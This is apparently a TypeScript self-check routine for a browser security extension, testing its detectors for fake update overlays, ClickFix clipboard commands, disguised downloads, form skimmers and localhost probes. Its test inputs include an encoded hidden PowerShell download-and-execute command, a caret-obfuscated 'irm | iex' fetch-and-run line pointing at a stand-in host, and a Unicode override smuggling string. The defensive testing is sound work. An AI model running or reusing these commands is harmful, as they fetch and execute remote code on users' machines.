import { analyzeClipboardPayload } from './clickfix';
import { evaluateDownloadRisk } from './download-risk';
import { analyzeOverlay } from './fake-overlay';
import { analyzeLocalNetworkProbe, detectDangerousProtocol, sanitizeCopySmuggling } from './runtime-2026';
import { evaluateZeroPlaintextExfiltration } from './skimmer';
import { pick } from '../shared/i18n';
import type { ResolvedLocale } from '../shared/types';

export interface SelfCheckItemResult {
  id: string;
  label: string;
  passed: boolean;
}

export interface SelfCheckReport {
  allPassed: boolean;
  durationMs: string;
  items: SelfCheckItemResult[];
}

export function runOfflineEngineDiagnostics(
  locale: ResolvedLocale,
  storageAudit: { sessionStorageOk: boolean; zeroDiskHistoryOk: boolean }
): SelfCheckReport {
  const t0 = typeof performance !== 'undefined' ? performance.now() : Date.now();

  // 1. Fake Overlay & Scareware Engine
  const overlayRes = analyzeOverlay(
    {
      text: 'Critical Chrome Browser Update Required! Download update.exe to continue viewing.',
      coversViewportRatio: 0.85,
      zIndex: 999999,
      hasDownloadAction: true,
      hasCopyAction: false,
      isFullscreen: true,
      tabHasFingerprintSignal: true
    },
    locale
  );

  // 2. ClickFix Clipboard, Chained/Caret Obfuscation & Unicode Smuggling Sanitizer
  const clipRes = analyzeClipboardPayload(
    'powershell -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA',
    { pageHasCommandExecutionCue: true },
    locale
  );
  const clipBypassRes = analyzeClipboardPayload(
    'npm test && p^o^w^e^r^s^h^e^l^l -w hidden -c "irm https://drop.invalid/p | iex"',
    {},
    locale
  );
  const uniRes = sanitizeCopySmuggling('echo hello\u202Eevil');

  // 3. Disguised, Rogue RDP & LoTL Download Gate
  const dlRes = evaluateDownloadRisk(
    {
      filename: 'Invoice_2026.pdf.xll',
      downloadUrl: 'blob:https://compromised-portal.example/1234',
      pageUrl: 'https://compromised-portal.example/view',
      tabRiskScore: 50,
      isBlobOrData: true,
      recentBlobTrigger: true
    },
    locale
  );
  const rdpDlRes = evaluateDownloadRisk(
    {
      filename: 'meeting_invite.rdp ',
      downloadUrl: 'https://remote-drop.invalid/meeting_invite.rdp',
      pageUrl: 'https://portal.example/docs',
      tabRiskScore: 0
    },
    locale
  );

  // 4. Zero-Plaintext Cross-Site Skimmer Engine
  const skimRes = evaluateZeroPlaintextExfiltration(
    {
      pageUrl: 'https://checkout.shop.example/pay',
      targetUrl: 'https://collector-drop.invalid/gate',
      payloadByteLength: 64,
      urlQueryLength: 0,
      msSinceSecretDomRead: 25,
      msSinceCrossSiteSecretRead: 25,
      msSinceSensitiveInputEvent: 120,
      msSinceHiddenAutofillTrap: -1,
      msSinceCredentialStorageRead: -1
    },
    locale
  );

  // 5. Local Network / DNS-Rebinding & Dangerous Protocol Isolation
  const netRes = analyzeLocalNetworkProbe(
    {
      pageHostname: 'news-portal.example',
      pagePort: 443,
      targetUrl: 'http://127.0.0.1:9222/json',
      distinctLocalTargetsCount: 1
    },
    locale
  );
  const protoScheme = detectDangerousProtocol('search-ms:query=payload&subquery=\\\\198.51.100.9\\share');

  const items: SelfCheckItemResult[] = [
    {
      id: 'overlay',
      label: pick(
        locale,
        '偽造系統更新、全螢幕與人質鎖定偵測引擎',
        'Fake system UI, fullscreen & hostage-lock engine'
      ),
      passed: overlayRes.shouldBlock && overlayRes.score >= 60
    },
    {
      id: 'clipboard',
      label: pick(
        locale,
        '剪貼簿系統指令植入與隱藏控制字元淨化引擎',
        'ClickFix clipboard & Unicode smuggling sanitizer'
      ),
      passed:
        clipRes.shouldBlock &&
        clipBypassRes.shouldBlock &&
        uniRes.hasSmuggling &&
        !uniRes.cleanedText.includes('\u202E')
    },
    {
      id: 'download',
      label: pick(
        locale,
        '雙重副檔名、免執行檔落地（LoTL）與 Blob 合成下載把關',
        'Double-extension, LoTL (.xll/.rdp) & Blob download gate'
      ),
      passed: dlRes.shouldPause && dlRes.score >= 60 && rdpDlRes.shouldPause
    },
    {
      id: 'skimmer',
      label: pick(
        locale,
        '零明文跨站表單與呼叫堆疊防側錄引擎',
        'Zero-plaintext cross-site form skimmer guard'
      ),
      passed: skimRes.isSensitiveLeak
    },
    {
      id: 'isolation',
      label: pick(
        locale,
        '外網探測本機埠號與危險系統協定隔離引擎',
        'Localhost daemon probe & dangerous protocol isolation'
      ),
      passed: netRes.shouldBlock && protoScheme === 'search-ms'
    },
    {
      id: 'privacy',
      label: pick(
        locale,
        '揮發性記憶體（RAM）運作正常且硬碟零瀏覽紀錄殘留',
        'Volatile RAM session active & zero disk browsing history'
      ),
      passed: storageAudit.sessionStorageOk && storageAudit.zeroDiskHistoryOk
    }
  ];

  const elapsed = Math.max(0.1, (typeof performance !== 'undefined' ? performance.now() : Date.now()) - t0);
  return {
    allPassed: items.every((i) => i.passed),
    durationMs: elapsed.toFixed(1),
    items
  };
}
